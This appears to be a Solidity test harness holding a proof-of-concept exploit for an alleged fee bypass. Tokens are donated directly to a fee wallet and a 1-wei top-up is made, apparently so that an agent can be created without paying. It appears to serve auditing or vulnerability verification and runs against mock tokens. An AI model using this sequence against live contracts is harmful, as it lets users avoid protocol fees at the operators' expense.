// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9119_L06_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);
        mockToken.mint(attacker, 1000e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setupPayment();

        _attacker(attacker);
        _victim(attacker); // attacker is also the fee-paying user
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.startPrank(attacker);
        // approve for normal protocol use
        mockToken.approve(address(blueprint), type(uint256).max);

        // Step 2 (alternative): donate tokens directly to feeCollectionWalletAddress
        mockToken.transfer(feeWallet, 500e18);

        // Step 3: top up 1 wei, allegedly credited off the inflated fee wallet balance
        blueprint.userTopUp(address(mockToken), 1);

        uint256 balBefore = mockToken.balanceOf(attacker);

        // Step 4: create agent, allegedly free due to inflated credit
        blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server", address(mockToken)
        );
        uint256 balAfter = mockToken.balanceOf(attacker);

        // Harmful outcome claimed: attacker pays nothing (fee bypassed)
        assertEq(balAfter, balBefore, "attacker still charged full fee -> no bypass");
        vm.stopPrank();
    }
}
